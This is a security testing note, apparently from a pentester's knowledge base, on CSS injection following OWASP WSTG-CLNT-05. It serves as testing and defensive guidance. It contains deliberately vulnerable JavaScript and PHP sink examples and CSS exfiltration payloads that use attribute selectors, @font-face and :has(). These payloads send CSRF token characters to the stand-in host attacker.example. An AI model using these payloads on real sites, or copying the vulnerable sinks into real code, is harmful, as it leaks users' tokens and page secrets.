# CSS Injection

CSS injection is the ability to make arbitrary CSS land in a page rendered on a trusted origin. It needs no script execution, so it survives most of the controls built to stop XSS — including a script-blocking CSP — and it still lets an attacker exfiltrate on-page secrets (anti-CSRF tokens, hidden field values, other users' data) character by character, or deface the page outright. OWASP tracks this as **WSTG-CLNT-05, Testing for CSS Injection**.

> [!warning] Authorized use only
> Every exfiltration technique below causes a victim's browser to send requests to an attacker-controlled endpoint. Use it only against systems you own or are explicitly authorized to test — a local lab, a deliberately vulnerable target, or a scoped engagement.

---

## Overview

OWASP WSTG defines the flaw plainly: an application that lets user-supplied CSS interfere with its own stylesheets. Root cause is one of three shapes — a `<style>` block echoing a request parameter unescaped, a script writing attacker-influenced data into `style.cssText` or a `style` attribute, or a page that lets users upload or link an external stylesheet. This is a different injection *context* from [[HTML-Injection-Vulnerability]] and [[Cross-Site-Scripting(XSS)]] — the sink is CSS syntax, not markup or script — and it is distinct from bypassing a policy that already blocks script, which is [[Content-Security-Policy-Bypass]]'s subject. Read this alongside, not instead of, both.

## How it works

WSTG's own sample DOM sink chains a URL fragment straight into `cssText`:

```javascript
if (location.hash.slice(1)) {
  document.getElementById("a1").style.cssText = "color: " + location.hash.slice(1);
}
```

The reflected server-side equivalent echoes a parameter inside a `<style>` block:

```php
<style>
p { color: <?php echo $_GET['color']; ?>; text-align: center; }
</style>
```

A third shape assigns attacker-influenced data directly to a `style` attribute, e.g. via jQuery's `.attr('style', …)`. All three give the attacker one or more CSS declarations inside an otherwise trusted stylesheet.

## Exfiltration techniques

**Attribute selectors — the core technique.** CSS selectors can read attribute values without ever running script. PortSwigger's documented pattern targets a token by name and brute-forces it one character at a time, firing a background request only when the guess matches:

```css
/* untested — brute-force one character; iterate a-z0-9 and shift the ^= index */
input[name="csrf"][value^="a"] {
  background-image: url(https://attacker.example/exfil/a);
}
```

`value^=` matches a prefix and `value$=` a suffix, so assigning the prefix check to one property (`background`) and the suffix check to another (`list-style-image`) doubles the leak rate. Hidden inputs (`type="hidden"`) don't paint a background, so PortSwigger's workaround targets a *sibling* instead via the `~` general-sibling combinator, applying the rule to elements that follow the hidden field.

**Confirming injection with an OAST callback.** Before brute-forcing anything, confirm live style injection by injecting an `@import` rule pointing at a collaborator-style domain and watching for the interaction — this is the first step in PortSwigger's Blind CSS Exfiltration research.

**Referer-based exfiltration.** WSTG describes triggering a further stylesheet `@import` to an attacker domain and reading the query string back off the `Referer` header the browser sends with that request — useful when the secret sits in the URL rather than the DOM.

**`@font-face` / `unicode-range` — for content selectors can't reach.** Attribute selectors only read attribute *values*, not element text. PortSwigger's "uBlock, I exfiltrate" research gets around that by declaring one custom font per character and letting the `unicode-range` property gate which codepoint triggers the font fetch:

```css
/* untested — one @font-face block per character to steal, each on a distinct URL path */
@font-face {
  src: url("https://attacker.example/a");
  unicode-range: U+0061;   /* fires only when a lowercase "a" is rendered */
  font-family: steal;
}
input { font-family: steal; }
```

The browser only downloads a font file when it needs to render a glyph in that range, so each request the attacker's server receives names the character present. The same research notes real limits: repeated characters generate no new request, and Chromium's asynchronous font loading loses the ordering Firefox's synchronous loading preserves.

**`:has()` for structural leaks.** PortSwigger's newer Blind CSS Exfiltration work adds `:has()` to style a parent based on a child's state — `div:has(input[value="1337"]) { background: url(/collect?v=1337); }` — extracting most form and anchor content with pure CSS alone.

**Legacy code execution (dead browsers only).** Pre-standardization CSS in Internet Explorer 7/8 (`expression()`) and Opera 8–12 (`-o-link`) could execute script from a CSS value. Both engines are retired; note the primitive for historical context, not as something to test for.

## How to test

Trace every place user input reaches a `<style>` block, a `style` attribute, `cssText`, or a stylesheet `@import`/`<link href>` target (code review, per WSTG — no scanner is named for this case). Confirm the injection is live with a harmless canary before attempting brute-force exfiltration, and demonstrate impact against one real secret already on the page (a CSRF token is the standard proof) rather than a synthetic value.

## Evidence to capture

The injected payload, the resulting rendered CSS (view-source or DevTools), and the HTTP request log on the attacker-controlled listener showing the exfiltrated characters arriving in sequence — that log is what turns "CSS injection" into a demonstrated data-disclosure finding in a report.

## Detection and remediation

Escape or reject user input before it reaches any CSS context — string concatenation into a stylesheet is the bug in every shape above. Where users must supply a stylesheet, parse and allowlist properties rather than passing text through; PortSwigger's remediation for this class is exactly that: adequate escaping plus a whitelist of which stylesheets can load. A strict `style-src` CSP narrows *where* stylesheets load from but does not stop injection into an already-trusted `<style>` block. Defenders: alert on outbound requests to unfamiliar hosts correlated with `Referer` query strings, and on `@import` targets outside an expected allowlist.

## References

- OWASP WSTG v4.2 — [Testing for CSS Injection](https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/11-Client-side_Testing/05-Testing_for_CSS_Injection)
- PortSwigger — [CSS injection (stored)](https://portswigger.net/kb/issues/00501301_css-injection-stored) / [CSS injection (reflected)](https://portswigger.net/kb/issues/00501300_css-injection-reflected)
- PortSwigger Research — [uBlock, I exfiltrate: exploiting ad blockers with CSS](https://portswigger.net/research/ublock-i-exfiltrate-exploiting-ad-blockers-with-css)
- PortSwigger Research — [Blind CSS Exfiltration: exfiltrate unknown web pages](https://portswigger.net/research/blind-css-exfiltration)
- PayloadsAllTheThings — [CSS Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/CSS%20Injection/)

## Related

- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] — why a script-blocking policy does not stop this class.
- [[Content-Security-Policy-Bypass]] — the neighbouring problem of a policy that fails to block script at all.
- [[HTML-Injection-Vulnerability]] — the markup-injection sibling this note's WSTG case sits next to.
- [[Cross-Site-Scripting(XSS)]] — the higher-severity outcome when a CSS sink also permits script.
- [[CSRF-Token-Flaws]] — the token-exfiltration scenario the attribute-selector technique most often targets.
- [[XS-Leaks]] — other side-channel techniques that leak page state without script execution.
- [[Client-Side-Resource-Manipulation]] — the neighbouring WSTG case for attacker-controlled resource *sources*, as opposed to injected style rules.
